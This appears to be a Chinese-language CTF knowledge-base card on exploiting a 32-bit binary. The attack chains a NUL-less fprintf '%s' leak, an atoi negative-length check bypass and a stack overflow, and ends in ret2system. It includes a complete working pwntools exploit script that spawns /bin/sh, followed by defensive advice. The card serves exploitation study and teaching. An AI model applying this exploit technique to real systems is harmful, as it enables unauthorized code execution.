---
id: binary-pwn-stack-atoi-negative-length-fprintf-nonul-leak-restore-pointer-ret2system
title: 32 位栈溢出链：read 满 0x40 不补 NUL 经 fprintf("Hello %s") 泄栈指针与 setbuf+21，atoi 负数过 signed 上限检查触发超大 read，回填被覆盖的 v5=&a1 后 ret2system
type: scenario
domain: binary
path: binary/pwn/stack
technique: atoi-negative-length-fprintf-nonul-leak-restore-stack-ptr-ret2system
tags:
- pwn
- stack
- stack-overflow
- info-leak
- negative-length
- signedness
- ret2libc
- ret2system
- i386
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1332
  verified_at: '2026-12-16T21:05:07+08:00'
  notes: 已对照原文全文与 28 张图核对（pwn 段图 21-28）：图21 checksec（i386-32-little/Partial RELRO/No canary/NX/No PIE 0x8048000）、图22 main（v5=&a1、nbytes=sub_804862D()、(signed int)nbytes>63、read(v1,&buf,nbytes)）、图23 sub_80485DB（read 0x40 + fprintf "Hello %s"）、图24 sub_804862D（read 0x10 + atoi）、图25 IDA 栈变量 anonymous_0、图26 distance -0x18、图27 真假 ret 标注、图28 载荷栈分布均与原文一致；已把卡片中三处图号引用（泄露原语 24→23、长度检查绕过 22、23→22、24、栈结构陷阱 23、25→22、25）修正为对应截图；payload 布局与原文 EXP 逐项一致，setbuf+21/stack+0x18 计算正确。题目无组件版本声明，affected_versions 留空正确。dedup 除自身外 top 候选均为其它 32 位栈溢出机制卡（related），非同链。未在本机复跑 EXP。
url: /docs/binary/pwn/stack/binary-pwn-stack-atoi-negative-length-fprintf-nonul-leak-restore-pointer-ret2system/
draft: false
kb_aliases:
- atoi 负数绕过长度检查
- fprintf %s 读穿泄露栈与 libc
- 栈溢出回填栈上指针
- 匿名栈槽 anonymous_0
- IDA ret 位置不可信
- pwndbg distance 定位返回地址
---

## 一句话结论

32 位 xpwn（i386-32-little、Partial RELRO、无 canary、NX、No PIE 0x8048000）有两个可组合缺陷：① `sub_80485DB` 把用户名 `read` 满 0x40 字节的栈缓冲区后用 `fprintf(a2, "Hello %s", &buf)` 回显——缓冲区没有 NUL 终止，`%s` 读穿到相邻栈变量，泄露出一个栈指针与 libc 中的 `setbuf+21`；② main 把 `atoi(read(0x10))` 的返回值存进 `size_t nbytes`，只用 `(signed int)nbytes > 63` 检查上限，输入负数（如 `-10`）即可通过，随后 `read(fileno(stdin), &buf, nbytes)` 收到巨大无符号长度造成栈溢出。溢出须回填被覆盖的栈上指针 `v5=&a1`（泄漏栈值 +0x18），且返回地址偏移要以调试器实测为准（IDA 栈视图显示的 ret 位置是错的），最后 `ret2system("/bin/sh")`。

## 原理

- **保护**（图 21 checksec）：Arch: i386-32-little；RELRO: Partial RELRO；Stack: No canary found；NX: NX enabled；PIE: No PIE（0x8048000）。
- **泄露原语**（图 23）：`sub_80485DB(FILE *stream, FILE *a2)` 里 `printf("Enter username: ")` 后 `read(fileno(stream), &buf, 0x40)` 再 `fprintf(a2, "Hello %s", &buf)`。`read` 不会补 `\x00`：发送恰好 0x40 字节（如 40 个 `a`）后 `%s` 一路读过后面的栈变量——原文 pwndbg 里 buf 之后先读到栈地址（`0xffc472f8` 一类，某个栈指针）、接着是 `0xf7598005`（`setbuf+21`，libc 返回地址）。由这两项可算：`&a1 = leaked_stack + 0x18`；`libc_base = setbuf_addr - 21 - libc.symbols['setbuf']`。
- **长度检查绕过**（图 22、24）：`sub_804862D()` 执行 `read(fileno(stdin), nptr, 0x10u); return atoi(nptr);`。main 中 `size_t nbytes = sub_804862D();` 然后 `if ((signed int)nbytes > 63) { puts("Too long!"); exit(1); }`，再 `read(v1, &buf, nbytes)`。输入 `-10`（十六进制 `0xfffffff6`）时，`(signed int)nbytes == -10` 不大于 63，检查通过；而传给 `read` 的 `size_t nbytes` 变成 `0xfffffff6`，远超 `char buf` 所在栈帧，形成任意长写入。
- **栈结构陷阱（v5=&a1）**（图 22、25）：main 有 `int *v5; v5 = &a1;`（`[ebp-8]`，IDA 栈视图标成 `anonymous_0`），位于溢出覆盖路径上。拿 'a' 无脑覆盖会改坏这个栈上指针；原文做法是回填泄漏算出的 `&a1`（同上 `stack_addr = leaked_stack + 0x18`）。
- **返回地址偏移坑**（图 26、27）：IDA 栈帧把保存的返回地址画在常规位置，但本题真正返回地址在 `ebp+0x14`（原文：ebp=0xffffcdc8，`0xffffcddc` 处的 `__libc_start_main+247` 才是真实 ret；用 pwndbg `distance 0xffffcddc 0xffffcdc4` 得 -0x18 确认）。以动态调试的 `stack`/`distance` 为准，别照抄 IDA。
- **payload 布局**（与原文 EXP 一致，图 28 验证分布正确）：
  `'a'*0x40` → 占满 buf；`p32(0xfffffff6)` → 回填 `nbytes` 槽（同时也是被 read 覆盖后的脏值修复）；`p32(stack_addr)` → 回填 `v5=&a1`；`'a'*0x18` → 填充至真实返回地址；`p32(system)` → ret 劫持；`p32(0x1)` → system 的假返回地址；`p32(binsh)` → `system("/bin/sh")` 的唯一参数。
- **为什么成立**：`atoi` 返回有符号 int，赋给 `size_t` 后再强转 `(signed int)` 检查，检查与实际使用（`read` 的 size_t count）类型口径不一致；`%s` 依赖 NUL 终止而 `read` 不保证；溢出直接覆盖真实返回地址实现控制流。

## 触发条件

- 32 位 ELF（无 PIE、无 canary、NX 开）提供：读到栈缓冲区的 `read` + `%s` 回显（无 NUL）；以及 `atoi`/有符号解析的长度值只做有符号上限检查后直接作 `read` 长度。
- 能通过两次输入（用户名、长度、密码）走完流程并控制字节流。
- 栈上存在必须保持语义的指针变量（本例 `v5=&a1`）——需先泄露栈地址再回填。

## 利用步骤

1. 发送 40 个 `a` 给用户名；从 `Hello aaaa...` 之后读出 4 字节栈地址和 4 字节 `setbuf+21`，算 `stack_addr = leaked+0x18`（&a1）和 `libc_base = setbuf_addr - 21 - libc.symbols['setbuf']`，进而 `system = libc_base + libc.symbols['system']`、`binsh = libc_base + 搜索 "/bin/sh"`。
2. 长度输入 ` -10`（原文 `p.sendline(' -10')`，前导空格为跳过 `"Please set the length..."` 的提示匹配）。
3. 构造溢出：`'a'*0x40 + p32(0xfffffff6) + p32(stack_addr) + 'a'*0x18 + p32(system) + p32(0x1) + p32(binsh)` 发送。
4. 进入 shell。

## PoC

```python
from pwn import *
context.log_level = 'debug'
elf = ELF('./xpwn')
p = process('./xpwn')
libc = elf.libc

p.recvuntil(b"Enter username: ")
p.send(b'a' * 40)
p.recvuntil(b'a' * 40)
stack_addr = u32(p.recv(4))
setbuf_addr = u32(p.recv(4))
stack_addr += 0x18                    # &a1（回填 v5 槽）
setbuf_addr -= 21
libc_base = setbuf_addr - libc.symbols['setbuf']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b"/bin/sh"))

p.recvuntil(b"Please set the length of password: ")
p.sendline(b' -10')
payload = b'a' * 0x40 + p32(0xfffffff6) + p32(stack_addr) + b'a' * 0x18
payload += p32(system) + p32(0x1) + p32(binsh)
p.recvuntil(b"): ")
p.send(payload)
p.interactive()
```

## 变体与关联

- 同类“负数绕过上限检查 → read/拷贝超大长度”既有卡：`binary-pwn-sandbox-escape-scanf-signed-negative-length-bypass`（scanf 负数写入 unsigned）、`binary-pwn-stack-abs-intmin-negative-remainder-stack-overflow`（abs(INT_MIN)%）、`ctf-pwn-int16-length-sign-bypass-sprintf-format-canary-orw`；本卡的具体路径是 `atoi` 返回值存 `size_t` + `(signed int) > 63` 检查 + `read(fileno, buf, nbytes)`，并额外带一个 `fprintf("Hello %s")` 无 NUL 泄漏先手。
- “read 不补 NUL 被 %s 读穿”的堆题版本见 `binary-pwn-heap-uninit-stack-buffer-leak-tcache-dup-malloc-hook`；本卡同时泄出栈地址与 libc 返回地址。
- 其它 printf 泄漏栈/返回地址的卡：`binary-pwn-stack-0x10-overflow-printf-rbp-leak-leave-ret-orw`、`binary-pwn-stack-short-overflow-pivot-stack-printf-bufaddr-secret-leak-ret2libc`（均为 %p/溢出驱动，机制不同）。

## 检测与防御

- 长度检查统一用无符号类型并在读入时判负（或把检查放在类型转换前的强类型上）；`read` 长度与声明缓冲区大小绑定校验（`nbytes <= sizeof(buf)`），不要 `size_t` 与 `(signed int)` 混用。
- `%s` 输出前给缓冲区写 `\0`（或用 `%.*s`/`write` 定长输出），消除读穿泄漏。
- 编译期：加 canary（`-fstack-protector-all`）、PIE、Full RELRO；敏感逻辑避免栈上裸指针跨用。
